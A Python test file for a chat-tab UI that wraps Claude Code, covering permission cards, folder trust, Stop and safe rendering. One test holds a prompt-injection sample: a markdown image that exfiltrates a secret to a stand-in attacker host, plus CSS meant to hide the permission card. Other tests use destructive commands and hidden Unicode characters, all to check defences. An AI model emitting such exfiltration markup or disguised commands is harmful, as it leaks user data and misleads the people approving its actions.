"""Chat tab (UI): sending, actions, permissions, questions, Stop, merged rendering and readable errors.

Until it is built into the workspace (task 8) the test builds `ChatTab` on its own page."""
import asyncio
import dataclasses
import inspect
import threading
from urllib.parse import quote

import pytest
from claude_agent_sdk import PermissionResultAllow, PermissionResultDeny, PermissionUpdate, ToolResultBlock, UserMessage
from claude_agent_sdk.types import PermissionRuleValue
from nicegui import events as ng_events
from nicegui import ui

from agenticworkspace import events
from agenticworkspace.chat import backend, trust
from agenticworkspace.chat import session as chats
from agenticworkspace.chat.model import Item
from agenticworkspace.i18n import t
from agenticworkspace.projects import service
from agenticworkspace.ui.components import chat_tab
from agenticworkspace.ui.components.chat_tab import (
    HINT,
    IMAGE_MAX_BYTES,
    IMAGES_MAX,
    PREVIEW_MAX,
    RENDER_TAIL,
    ChatTab,
    also_text,
    permission_detail,
    permission_note,
    permission_params,
    permission_preview,
    permission_tone,
    project_hint,
    renumber_tokens,
    still_asks,
    tab_key,
    tail_start,
)
from chat_fakes import (
    ACCEPTED,
    WAIT,
    FakeBackend,
    PermissionAsk,
    fake_factory,
    init,
    result,
    text,
    tool,
)
from conftest import wait_until


@pytest.fixture
def ctx(tmp_path, fake_claude):
    root = tmp_path / "P"
    root.mkdir()
    return service.open_project(str(root))


def _backend(*replies) -> FakeBackend:
    z = FakeBackend(list(replies))
    backend.set_factory(fake_factory(z))
    return z


def _tool_result(tool_id: str, text: str, *, error: bool = False) -> UserMessage:
    return UserMessage(content=[ToolResultBlock(tool_id, text, is_error=error)])


async def _open(user, chat, path: str, diffs: list | None = None, on_open=None) -> ChatTab:
    holder: dict[str, ChatTab] = {}

    @ui.page(path)
    def page() -> None:
        with ui.tabs() as tabs:
            pass
        with ui.tab_panels(tabs).classes("w-full") as panels:
            pass

        async def on_diff(file_path: str) -> None:
            if diffs is not None:
                diffs.append(file_path)

        holder["z"] = ChatTab(chat, tabs, panels, on_close=lambda _t: None, on_diff=on_diff, on_open=on_open)
        tabs.set_value(holder["z"].key)

    await user.open(path)
    return holder["z"]


def _first(chat, kind: str) -> Item:
    return next(i for i in chat.conv.items if i.kind == kind)


def _classes(user, marker: str) -> list[str]:
    return next(iter(user.find(marker=marker).elements)).classes


def test_tab_key():
    assert tab_key("abc") == "c:abc"


async def test_enter_sends_and_shows_bubble_and_reply(user, ctx):
    z = _backend([init(), text("Zdravo, kako lahko pomagam?"), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-enter")
    user.find(marker="chat-input").type("Živjo").trigger("keydown.enter")
    await user.should_see("Zdravo, kako lahko pomagam?")
    await user.should_see("Živjo")
    await user.should_see("Claude")
    assert z.received == ["Živjo"]
    entry = next(iter(user.find(marker="chat-input").elements))
    assert entry.value == ""


async def test_line_breaks_in_reply_stay(user, ctx):
    """Claude often writes line by line without list marks (as in a terminal): each stays on its own line."""
    _backend([init(), text("Sava – najdaljša reka\nDrava – teče skozi Maribor"), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-line-breaks")
    user.find(marker="chat-input").type("Naštej reke").trigger("keydown.enter")
    await wait_until(lambda: not chat.active)
    html = await _reply_html(user, "Drava")
    assert "reka<br" in html


async def _reply_html(user, containing: str) -> str:
    """innerHTML of the rendered Markdown of a reply that contains `containing` (what the WebView gets)."""
    def find() -> str | None:
        return next((e.props["innerHTML"] for e in user.client.elements.values()
                     if "aw-chat-md" in e.classes and containing in (e.props.get("innerHTML") or "")), None)
    await wait_until(lambda: find() is not None)
    return find() or ""


async def test_reply_without_images_and_raw_html(user, ctx):
    """Prompt injection: an image from the reply would load by itself (data exfiltration in the URL), `<style>` would
    cover the permission card. The WebView gets only a link and text."""
    _backend([init(), text("Iznos ![x](https://napadalec/x?d=tajno) <style>.aw-chat-perm-cmd{color:red}</style>"),
              result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-safe")
    await chat.send("preberi README")
    await wait_until(lambda: not chat.active)
    html = await _reply_html(user, "Iznos")
    assert "<img" not in html and "<style" not in html
    assert '<a href="https://napadalec/x?d=tajno">x</a>' in html


async def test_action_expands_with_command_and_output(user, ctx):
    _backend([init(), tool("tu1", "Bash", {"command": "echo zivjo"}), _tool_result("tu1", "izpis-ukaza"),
              text("Končano."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-action")
    await chat.send("zaženi")
    await user.should_see("Končano.")
    await user.should_see("Zagnal")
    await user.should_not_see("izpis-ukaza")
    user.find(marker="chat-action:tu1").click()
    await user.should_see("izpis-ukaza")
    await user.should_see(marker="chat-copy-command:tu1")


async def test_consecutive_reads_one_row(user, ctx):
    _backend([init(), tool("r1", "Read", {"file_path": r"C:\P\a.py"}), _tool_result("r1", "a"),
              tool("r2", "Read", {"file_path": r"C:\P\b.py"}), _tool_result("r2", "b"), text("Prebrano."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-reads")
    await chat.send("preberi")
    await user.should_see("Prebrano.")
    await user.should_see("2 datoteki")
    await user.should_not_see(marker="chat-action:r2")


async def test_diffs_call_on_diff(user, ctx):
    path = r"C:\P\README.md"
    _backend([init(), tool("e1", "Edit", {"file_path": path, "old_string": "a", "new_string": "b\nc"}),
              _tool_result("e1", "ok"), result()])
    chat = chats.get().new(ctx)
    diffs: list[str] = []
    await _open(user, chat, "/test-chat-diff", diffs)
    await chat.send("uredi")
    await user.should_see("Uredil")
    await user.should_see("+2")
    user.find(marker="chat-diff:e1").click()
    await wait_until(lambda: diffs == [path])


async def test_permission_card_allow_answers_session(user, ctx):
    d = PermissionAsk("Bash", {"command": "pip install x"})
    _backend([init(), d, text("Nameščeno."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-allow")
    await chat.send("namesti")
    await user.should_see("Claude želi zagnati ukaz")
    await user.should_see("pip install x")
    pid = _first(chat, "permission").id
    user.find(marker=f"chat-allow:{pid}").click()
    await wait_until(lambda: d.outcome is not None)
    assert isinstance(d.outcome, PermissionResultAllow)
    await user.should_see("Nameščeno.")
    await user.should_not_see(marker=f"chat-allow:{pid}")
    await user.should_see("Dovoljeno")
    assert "aw-chat-perm--ok" in _classes(user, f"chat-card:{pid}")      # green border


async def test_send_not_primary_while_card_waits(user, ctx):
    """DESIGN §2: at most one filled button in view — while a card waits, only its button (Allow) is primary."""
    d = PermissionAsk("Bash", {"command": "ls"})
    _backend([init(), d, text("Opravljeno."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-one-primary")
    assert "aw-btn--pri" in _classes(user, "chat-send")
    await chat.send("zaženi")
    await user.should_see("Claude želi zagnati ukaz")
    pid = _first(chat, "permission").id
    await wait_until(lambda: "aw-btn--pri" not in _classes(user, "chat-send"))
    assert "aw-btn--pri" in _classes(user, f"chat-allow:{pid}")
    user.find(marker=f"chat-allow:{pid}").click()
    await user.should_see("Opravljeno.")
    await wait_until(lambda: "aw-btn--pri" in _classes(user, "chat-send"))


def test_text_of_cards_with_same_rule():
    """The Slovene noun form after "for" follows the count (singular, dual, 3–4, 5+; the last two digits); the
    plural verb only with the "Always" button."""
    assert also_text(1, project=False) == "»Dovoli v tej seji« velja tudi za 1 čakajočo kartico istega pravila."
    assert also_text(2, project=True) == ("»Dovoli v tej seji« in »Vedno v tem projektu« veljata tudi za "
                                          "2 čakajoči kartici istega pravila.")
    assert [also_text(n, project=False).split(" za ")[1] for n in (3, 5, 102)] == [
        "3 čakajoče kartice istega pravila.", "5 čakajočih kartic istega pravila.",
        "102 čakajoči kartici istega pravila."]


def _web(n: int) -> PermissionAsk:
    d = PermissionAsk("WebFetch", {"url": f"https://example.com/{n}"}, suggestions=[PermissionUpdate(
        type="addRules", destination="localSettings", behavior="allow",
        rules=[PermissionRuleValue("WebFetch", "domain:example.com")])])
    d.ctx = dataclasses.replace(d.ctx, tool_use_id=f"tu-splet-{n}")
    return d


async def test_card_tells_how_many_waiting_the_rule_allows(user, ctx):
    """A card rendered before another request of the same domain counts that one too (without re-rendering the card: a
    typed deny reason stays); once the other no longer waits, the line is gone."""
    a, b = _web(1), _web(2)
    cards: list[str] = []

    async def in_turn(ask) -> None:
        first = asyncio.ensure_future(a(ask))
        await wait_until(lambda: bool(cards) and bool(user.find(marker=f"chat-allow:{cards[0]}").elements))
        await asyncio.gather(first, b(ask))

    _backend([init(), tool("tu-splet-1", "WebFetch", a.inp), tool("tu-splet-2", "WebFetch", b.inp),
              in_turn, text("Prebrano."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-same-rule")
    await chat.send("preberi")
    await wait_until(lambda: any(i.kind == "permission" for i in chat.conv.items))
    cards.append(_first(chat, "permission").id)
    pa = cards[0]
    await user.should_see(marker=f"chat-allow:{pa}")
    user.find(marker=f"chat-deny:{pa}").click()
    user.find(marker=f"chat-reason:{pa}").type("še razmišljam")
    await wait_until(lambda: sum(i.kind == "permission" for i in chat.conv.items) == 2)
    pb = [i for i in chat.conv.items if i.kind == "permission"][1].id
    await user.should_see("veljata tudi za 1 čakajočo kartico istega pravila", marker=f"chat-also:{pa}")
    await user.should_see(marker=f"chat-also:{pb}")
    assert next(iter(user.find(marker=f"chat-reason:{pa}").elements)).value == "še razmišljam"
    chat.answer_permission(pb, "allow")
    await user.should_not_see(marker=f"chat-also:{pa}")
    chat.answer_permission(pa, "allow")
    await user.should_see("Prebrano.")


async def test_only_first_waiting_card_has_filled_button(user, ctx):
    """DESIGN §2: with several waiting cards only the first one (conversation order) has a filled button; once it is
    decided, the next one gets it (without re-rendering the card)."""
    a, b = _web(1), _web(2)

    async def at_once(ask) -> None:
        await asyncio.gather(a(ask), b(ask))

    _backend([init(), tool("tu-splet-1", "WebFetch", a.inp), tool("tu-splet-2", "WebFetch", b.inp),
              at_once, text("Prebrano."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-first-filled")
    await chat.send("preberi")
    await wait_until(lambda: sum(i.kind == "permission" for i in chat.conv.items) == 2)
    pa, pb = (i.id for i in chat.conv.items if i.kind == "permission")
    await user.should_see(marker=f"chat-allow:{pb}")
    await wait_until(lambda: "aw-btn--pri" in _classes(user, f"chat-allow:{pa}")
                  and "aw-btn--pri" not in _classes(user, f"chat-allow:{pb}"))
    user.find(marker=f"chat-deny:{pb}").click()
    user.find(marker=f"chat-reason:{pb}").type("ne vem še")
    chat.answer_permission(pa, "allow")
    await wait_until(lambda: "aw-btn--pri" in _classes(user, f"chat-allow:{pb}"))
    assert next(iter(user.find(marker=f"chat-reason:{pb}").elements)).value == "ne vem še"
    chat.answer_permission(pb, "allow")
    await user.should_see("Prebrano.")


def test_decided_card_colour():
    """Green once and in this session, orange permanently in the project, red denied; no colour while waiting."""
    def card(state: str, output: str = "") -> Item:
        return Item("p", "permission", tool="Bash", state=state, output=output)

    assert [permission_tone(card("allowed")), permission_tone(card("allowed", chats.SESSION_NOTE)),
            permission_tone(card("allowed", chats.PROJECT_NOTE)), permission_tone(card("denied", "ne")),
            permission_tone(card("pending"))] == ["ok", "ok", "project", "denied", ""]


async def test_deny_with_reason(user, ctx):
    d = PermissionAsk("Bash", {"command": "rm -rf build"})
    _backend([init(), d, result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-deny")
    await chat.send("počisti")
    await user.should_see("rm -rf build")
    pid = _first(chat, "permission").id
    await user.should_not_see(marker=f"chat-reason:{pid}")
    user.find(marker=f"chat-deny:{pid}").click()
    user.find(marker=f"chat-reason:{pid}").type("raje ne")
    user.find(marker=f"chat-deny-confirm:{pid}").click()
    await wait_until(lambda: d.outcome is not None)
    assert isinstance(d.outcome, PermissionResultDeny) and d.outcome.message == "raje ne"
    await user.should_see("Zavrnjeno")
    await user.should_see("raje ne")
    assert "aw-chat-perm--denied" in _classes(user, f"chat-card:{pid}")


async def test_question_with_options_answers(user, ctx):
    question = {"questions": [{"question": "Katero barvo?", "header": "Barva", "multiSelect": False,
                                "options": [{"label": "Modra", "description": "hladna"},
                                            {"label": "Rdeča", "description": "topla"}]}]}
    d = PermissionAsk("AskUserQuestion", question)
    _backend([init(), d, text("Izbrali ste modro."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-question")
    await chat.send("vprašaj me")
    await user.should_see("Katero barvo?")
    qid = _first(chat, "question").id
    user.find(marker=f"chat-option:{qid}:0:0").click()
    user.find(marker=f"chat-answer:{qid}").click()
    await wait_until(lambda: d.outcome is not None)
    assert d.outcome.updated_input["answers"] == {"Katero barvo?": "Modra"}
    await user.should_see("Izbrali ste modro.")
    await user.should_not_see(marker=f"chat-answer:{qid}")


async def test_stop_while_running_interrupts(user, ctx):
    z = _backend([init(), text("Delam …"), WAIT])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-stop")
    await chat.send("dolgo")
    await user.should_see("Delam …")             # the reply runs (the backend exists)
    await user.should_see(marker="chat-stop")
    await user.should_see(marker="chat-send")  # a message may still go during work (C2)
    user.find(marker="chat-stop").click()
    await wait_until(lambda: z.interrupted)
    await wait_until(lambda: not chat.active)
    await user.should_see(marker="chat-send")
    await user.should_see("Ustavljeno.")


async def test_message_during_work_from_input(user, ctx):
    z = _backend([init(), text("Delam …"), WAIT], [ACCEPTED])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-during-work")
    await chat.send("dolgo")
    await user.should_see("Delam …")
    await wait_until(lambda: chat.accepts)
    user.find(marker="chat-input").type("še to").trigger("keydown.enter")
    await wait_until(lambda: z.received == ["dolgo", "še to"])
    await user.should_see("še to")
    await user.should_see("med delom")
    assert next(iter(user.find(marker="chat-input").elements)).value == ""
    await chat.stop()


async def test_input_stays_during_start(user, ctx):
    """Until Claude Code has the first message, the second does not go — the text stays in the input, with a notice."""
    import asyncio

    class Slow(FakeBackend):
        def __init__(self) -> None:
            super().__init__([[init(), WAIT]])
            self.launch = asyncio.Event()

        async def send(self, text, images=()):
            await self.launch.wait()
            return await super().send(text, images)

    z = Slow()
    backend.set_factory(fake_factory(z))
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-during-start")
    await chat.send("prvo")
    user.find(marker="chat-input").type("prehitro").trigger("keydown.enter")
    await user.should_see("Claude Code se zaganja ali ustavlja")
    assert next(iter(user.find(marker="chat-input").elements)).value == "prehitro"
    z.launch.set()
    await chat.stop()


async def test_btw_answers_on_the_side(user, ctx):
    """`/btw <question>`: the answer in a box above the input, the chat stays unchanged; ✕ closes it."""
    z = _backend()
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-btw")
    user.find(marker="chat-input").type("prvo").trigger("keydown.enter")
    await wait_until(lambda: not chat.active and chat.session_id == "s1")
    before = chat.conv.to_json()
    user.find(marker="chat-input").type("/btw Kaj je to?").trigger("keydown.enter")
    await user.should_see("Ob strani: Kaj je to?")
    await user.should_see(marker="chat-aside")
    assert z.asides == [("Kaj je to?", [])] and chat.conv.to_json() == before and z.received == ["prvo"]
    assert next(iter(user.find(marker="chat-input").elements)).value == ""
    user.find(marker="chat-aside-close").click()
    await user.should_not_see(marker="chat-aside")


async def test_btw_error_stays_in_box(user, ctx):
    z = _backend()
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-btw-error")
    user.find(marker="chat-input").type("prvo").trigger("keydown.enter")
    await wait_until(lambda: not chat.active and chat.session_id == "s1")
    z.aside_replies = [backend.AsideError("Stranski odgovor ni prišel pravočasno — poskusi znova.")]
    user.find(marker="chat-input").type("/btw Kaj?").trigger("keydown.enter")
    await user.should_see("Stranski odgovor ni prišel pravočasno — poskusi znova.")
    assert "aw-chat-aside--err" in _classes(user, "chat-aside")


async def test_btw_in_empty_chat_stays_in_input(user, ctx):
    z = _backend()
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-btw-empty")
    user.find(marker="chat-input").type("/btw Kaj?").trigger("keydown.enter")
    await user.should_see("Pogovor je še prazen")
    await user.should_not_see(marker="chat-aside")
    assert next(iter(user.find(marker="chat-input").elements)).value == "/btw Kaj?"
    assert z.cfgs == [] and chat.conv.items == []


def test_hint_mentions_btw():
    assert "/btw" in t(HINT)


async def test_flush_renders_item_once(user, ctx):
    chat = chats.get().new(ctx)
    holder = await _open(user, chat, "/test-chat-flush")
    rendered: list[str] = []
    original = holder._render_item
    holder._render_item = lambda item: (rendered.append(item.id), original(item))
    item = chat.conv.add(Item("t0", "text"))
    for n in range(50):
        item.text = f"besedilo {n}"
        events.publish("chat.changed", chat_id=chat.id, items=["t0"])
    events.publish("chat.changed", chat_id="drug-pogovor", items=["t0"])
    holder._flush()
    assert rendered == ["t0"]
    assert len(user.find(marker="chat-item:t0").elements) == 1
    await user.should_see("besedilo 49")
    await user.should_not_see("besedilo 48")


async def test_error_in_chat_readable(user, ctx):
    _backend([init(), RuntimeError("proces je umrl")])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-error")
    await chat.send("x")
    await user.should_see("Claude Code se je nepričakovano ustavil.")
    await wait_until(lambda: not chat.active)
    await user.should_see(marker="chat-send")
    entry = next(iter(user.find(marker="chat-input").elements))
    assert entry.enabled


async def test_tab_title_and_state_sign(user, ctx):
    _backend([init(), text("V redu."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-title")
    await user.should_see("Nov pogovor")
    await chat.send("Popravi teste")
    await wait_until(lambda: not chat.active)
    await user.should_see("Popravi teste", marker="tab-title")
    await user.should_see(marker=f"chat-state:{chat.id}")


def test_permission_preview_shows_edit_content():
    """The permission card of an edit shows what will be written (like a diff in a terminal), not only the path."""
    edit = Item("p1", "permission", tool="Edit",
                input={"file_path": "a.py", "old_string": "x = 1\ny = 2", "new_string": "x = 1\ny = 3"})
    assert permission_preview(edit).splitlines() == [" x = 1", "-y = 2", "+y = 3"]
    write = Item("p2", "permission", tool="Write", input={"file_path": "b.py", "content": "print(1)\n"})
    assert permission_preview(write) == "print(1)\n"
    multi = Item("p3", "permission", tool="MultiEdit", input={
        "file_path": "c.py", "edits": [{"old_string": "a", "new_string": "b"}, {"old_string": "c", "new_string": "d"}]})
    assert permission_preview(multi).splitlines() == ["-a", "+b", "…", "-c", "+d"]
    assert permission_preview(Item("p4", "permission", tool="Bash", input={"command": "ls"})) == ""
    long_write = Item("p5", "permission", tool="Write", input={"file_path": "d", "content": "x" * (PREVIEW_MAX + 5)})
    assert permission_preview(long_write).endswith(f"… skrajšano ({PREVIEW_MAX + 5} znakov)")


async def test_edit_card_shows_change(user, ctx):
    d = PermissionAsk("Edit", {"file_path": r"C:\P\a.py", "old_string": "y = 2", "new_string": "y = 3"})
    _backend([init(), d, result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-edit-card")
    await chat.send("uredi")
    await user.should_see("Claude želi urediti datoteko")
    pid = _first(chat, "permission").id
    await user.should_see(marker=f"chat-preview:{pid}")
    preview = next(iter(user.find(marker=f"chat-preview:{pid}").elements)).content
    # diff as in the Diff tab: removed/added highlighted, code by extension (.py)
    assert 'aw-dl--del"><span class="aw-chat-dl-sign">−</span>' in preview
    assert 'aw-dl--add"><span class="aw-chat-dl-sign">+</span>' in preview
    assert '<span class="aw-hl-n">3</span>' in preview
    chat.answer_permission(pid, "deny")
    await wait_until(lambda: not chat.active)


async def test_allow_in_session_with_mode_updates_picker(user, ctx):
    """An "accept edits in this session" suggestion changes the CLI mode; the picker must show the real mode."""
    mode = PermissionUpdate(type="setMode", mode="acceptEdits", destination="session")
    d = PermissionAsk("Edit", {"file_path": r"C:\P\a.py", "old_string": "a", "new_string": "b"}, suggestions=[mode])
    _backend([init(), d, result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-mode-from-suggestion")
    picker = next(iter(user.find(marker="chat-mode").elements))
    assert picker.text == "Vprašaj pred dejanjem"
    await chat.send("uredi")
    await wait_until(lambda: any(i.kind == "permission" for i in chat.conv.items))
    chat.answer_permission(_first(chat, "permission").id, "session")
    await wait_until(lambda: not chat.active)
    await wait_until(lambda: picker.text == "Samodejno urejanje")


async def test_empty_chat_offers_mode_first(user, ctx):
    """An empty chat shows the modes before the first message; the choice and the picker below agree."""
    _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-start-mode")
    await user.should_see("Vsa dovoljenja", marker=f"chat-start:{chats.ALL_MODE}")
    await user.should_not_see(marker="chat-start-note")

    def pressed() -> list[str]:
        return [m for m, b in tab.start_btns.items() if b.props.get("aria-pressed") == "true"]

    assert (list(tab.start_btns), pressed()) == (["default", "acceptEdits", "plan", chats.ALL_MODE], ["default"])
    user.find(marker=f"chat-start:{chats.ALL_MODE}").click()
    await wait_until(lambda: chat.mode == chats.ALL_MODE)
    assert (tab.mode_btn.text, pressed()) == ("Vsa dovoljenja", [chats.ALL_MODE])
    assert "aw-chat-pick--all" in tab.mode_btn.classes and tab.mode_btn.props["icon"] == "warning"
    await user.should_see(marker="chat-start-note")
    user.find(marker="chat-mode").click()
    user.find(marker="chat-mode:plan").click()
    await wait_until(lambda: pressed() == ["plan"])
    assert "aw-chat-pick--all" not in tab.mode_btn.classes and tab.mode_btn.props["icon"] == "verified_user"
    await chat.send("Živjo")
    await wait_until(lambda: not tab.empty.visible)


async def test_picker_offers_all_permissions(user, ctx):
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-picker-all")
    user.find(marker="chat-mode").click()
    user.find(marker=f"chat-mode:{chats.ALL_MODE}").click()
    await wait_until(lambda: chat.mode == chats.ALL_MODE)


async def test_reopened_tab_shows_all_permissions(user, ctx):
    """A rebuilt page: the warning look comes from the session, not from the click."""
    chat = chats.get().new(ctx)
    await chat.set_mode(chats.ALL_MODE)
    tab = await _open(user, chat, "/test-chat-reopened-all")
    assert tab.mode_btn.text == "Vsa dovoljenja" and "aw-chat-pick--all" in tab.mode_btn.classes


def test_always_in_project_hint():
    assert project_hint([], None) == ""
    assert project_hint(["Bash(npm test:*)"], None) == (
        "Brez vprašanja tudi v prihodnjih pogovorih: »Bash(npm test:*)« "
        "(zapiše se v .claude/settings.local.json projekta; urejanje: Nastavitve → Dovoljenja).")
    assert "»Samodejno urejanje«" in project_hint([], "acceptEdits")


def test_always_in_project_hint_says_what_still_asks():
    """A part that deletes or runs code, and a script block `{ … }`, will still ask despite "Always" — the hint
    says so."""
    command = Item(id="p", kind="permission", tool="PowerShell",
                input={"command": "Get-ChildItem | ForEach-Object { $_.Name }; Remove-Item x"})
    hint = project_hint(["PowerShell(Get-ChildItem *)"], None, still_asks(command))
    assert "»PowerShell(Get-ChildItem *)«" in hint
    assert "»Remove-Item«" in hint and "skriptnim blokom" in hint
    assert still_asks(Item(id="b", kind="permission", tool="Bash", input={"command": "npm test"})) == ""
    push = still_asks(Item(id="g", kind="permission", tool="Bash", input={"command": "git push --force"}))
    assert "»git push«" in push and "varnih" in push
    loop = still_asks(Item(id="z", kind="permission", tool="Bash", input={"command": "for f in a; do ls $f; done"}))
    assert "zanke" in loop
    assert still_asks(Item(id="r", kind="permission", tool="Read", input={"file_path": "a"})) == ""


def test_always_in_project_hint_reveals_and_truncates():
    """The rule comes from the model's command: invisible/reversed characters shown, long ones truncated, too
    many rules counted."""
    hint = project_hint(["Bash(echo a‮:*)"], None)
    assert "‮" not in hint and "U+202E" in hint
    long_write = project_hint(["Bash(" + "x" * 300 + ":*)"], None)
    assert "»Bash(" + "x" * 115 + "…«" in long_write        # 120 characters of the rule, then "…"
    many = project_hint([f"Bash(ukaz{i}:*)" for i in range(8)], None)
    assert "ukaz4" in many and "ukaz5" not in many and "in še 3" in many


async def test_card_always_in_project(user, ctx):
    """The "Always in this project" button with the rule's hint; a click allows and the outcome says so. No
    suggestion, no button."""
    rule = PermissionUpdate(type="addRules", destination="localSettings", behavior="allow",
                               rules=[PermissionRuleValue("Bash", 'echo "a":*')])
    d = PermissionAsk("Bash", {"command": 'echo "a"'}, suggestions=[rule])
    no_suggestion = PermissionAsk("Bash", {"command": "ls"})
    _backend([init(), d, no_suggestion, result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-always-in-project")
    await chat.send("zaženi")
    await wait_until(lambda: any(i.kind == "permission" for i in chat.conv.items))
    pid = _first(chat, "permission").id
    await user.should_see(marker=f"chat-project:{pid}")
    button = next(iter(user.find(marker=f"chat-project:{pid}").elements))
    assert 'Bash(echo "a":*)' in button.props["aria-description"]
    hint = next(iter(user.find(marker=f"chat-project-desc:{pid}").elements))     # visible, not only in the tooltip
    assert 'Bash(echo "a":*)' in hint.text
    # the hint is UI text (Sans), not tool parameters (Mono) — DESIGN: Mono only for code, paths, branches …
    assert "aw-chat-perm-hint" in hint.classes and "aw-chat-perm-params" not in hint.classes
    user.find(marker=f"chat-project:{pid}").click()
    await user.should_see("Dovoljeno v tem projektu")
    assert "aw-chat-perm--project" in _classes(user, f"chat-card:{pid}")
    await wait_until(lambda: len([i for i in chat.conv.items if i.kind == "permission"]) == 2)
    other = [i for i in chat.conv.items if i.kind == "permission"][1].id
    await user.should_see(marker=f"chat-session:{other}")
    await user.should_not_see(marker=f"chat-project:{other}")
    chat.answer_permission(other, "allow")
    await wait_until(lambda: not chat.active)
    assert d.outcome == PermissionResultAllow(updated_permissions=[rule])


# --- folder trust (security review S2) --------------------------------------------------------------------------------
@pytest.fixture
def untrusted(monkeypatch):
    monkeypatch.setattr(trust, "claude_trusts", lambda _path: False)     # `fake_claude` trusts every folder otherwise


async def test_trust_card_trust(user, ctx, untrusted):
    z = _backend([init(), text("Zdaj delam."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-trust")
    await chat.send("živjo")
    await user.should_see("Zaupaš tej mapi?")
    await user.should_see(str(ctx.root))
    await user.should_see("CLAUDE.md")
    trust_id = _first(chat, "trust").id
    user.find(marker=f"chat-trust:{trust_id}").click()
    await user.should_see("Zdaj delam.")
    assert z.cfg is not None and z.cfg.trusted
    await user.should_see("Mapa je zaupana")
    await user.should_not_see(marker=f"chat-trust:{trust_id}")
    await user.should_not_see(marker=f"chat-distrust:{trust_id}")


async def test_send_not_primary_during_trust_question(user, ctx, untrusted):
    _backend([init(), text("Zdaj delam."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-trust-primary")
    await chat.send("živjo")
    await user.should_see("Zaupaš tej mapi?")
    trust_id = _first(chat, "trust").id
    await wait_until(lambda: "aw-btn--pri" not in _classes(user, "chat-send"))
    user.find(marker=f"chat-trust:{trust_id}").click()
    await user.should_see("Zdaj delam.")
    await wait_until(lambda: "aw-btn--pri" in _classes(user, "chat-send"))


async def test_trust_card_do_not_trust(user, ctx, untrusted):
    z = _backend([init(), text("Delam brez nastavitev."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-do-not-trust")
    await chat.send("živjo")
    await user.should_see("Zaupaš tej mapi?")
    trust_id = _first(chat, "trust").id
    user.find(marker=f"chat-distrust:{trust_id}").click()
    await user.should_see("Delam brez nastavitev.")
    assert z.cfg is not None and not z.cfg.trusted
    await user.should_see("Brez nastavitev projekta")
    await user.should_not_see(marker=f"chat-trust:{trust_id}")


async def test_trust_card_stop_cancels(user, ctx, untrusted):
    z = _backend([init(), text("Ne bi smelo teči."), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-trust-stop")
    await chat.send("živjo")
    await user.should_see("Zaupaš tej mapi?")
    trust_id = _first(chat, "trust").id
    user.find(marker="chat-stop").click()
    await wait_until(lambda: not chat.active)
    await user.should_see("Preklicano")
    await user.should_see("Ustavljeno.")
    await user.should_not_see(marker=f"chat-trust:{trust_id}")
    assert z.cfg is None


def test_hidden_chars_in_permission_are_visible():
    command = Item("p1", "permission", tool="Bash", input={"command": "echo ok\u202e#txt.exe\u200b"})
    d = permission_detail(command)
    assert "\u202e" not in d and "\u200b" not in d
    assert "⟨U+202E⟩" in d and "⟨U+200B⟩" in d
    write_item = Item("p2", "permission", tool="Write", input={"file_path": "x.txt", "content": "a\u2066b\ufeff"})
    p = permission_preview(write_item)
    assert "⟨U+2066⟩" in p and "⟨U+FEFF⟩" in p and "\u2066" not in p


async def test_denied_edit_without_counts_and_error(user, ctx):
    payload = {"file_path": f"{ctx.root}/a.txt", "old_string": "a", "new_string": "b"}
    _backend([init(), tool("tu-Edit", "Edit", payload), PermissionAsk("Edit", payload),
              _tool_result("tu-Edit", "Uporabnik je zavrnil.", error=True), result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-denied-edit")
    await chat.send("uredi")
    await user.should_see("Claude želi urediti datoteko")
    pid = _first(chat, "permission").id
    user.find(marker=f"chat-deny:{pid}").click()
    user.find(marker=f"chat-deny-confirm:{pid}").click()
    await wait_until(lambda: not chat.active)
    await user.should_see("zavrnjeno")
    await user.should_not_see("+1")
    await user.should_not_see("napaka")


async def test_long_chat_renders_only_last_messages(user, ctx):
    """Review C10: a restored long chat does not render all items at once; older ones on request."""
    _backend()
    chat = chats.get().new(ctx)
    for n in range(130):
        chat.conv.add(Item(f"u{2 * n}", "user", text=f"vprašanje {n:03d}"))
        chat.conv.add(Item(f"t{2 * n + 1}", "text", text=f"odgovor {n:03d}"))
    holder = await _open(user, chat, "/test-chat-long")
    await user.should_see("odgovor 129")
    await user.should_not_see("vprašanje 000")
    assert len(holder._rows) <= 200
    user.find(marker="chat-older").click()
    await user.should_see("vprašanje 000")
    await user.should_not_see(marker="chat-older")


async def test_decided_card_without_emphasis(user, ctx):
    d = PermissionAsk("Bash", {"command": "ls"})
    _backend([init(), d, result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-decided")
    await chat.send("izpiši")
    await user.should_see("Claude želi zagnati ukaz")
    pid = _first(chat, "permission").id
    card = next(iter(user.find(marker=f"chat-card:{pid}").elements))
    assert "aw-chat-perm--done" not in card.classes
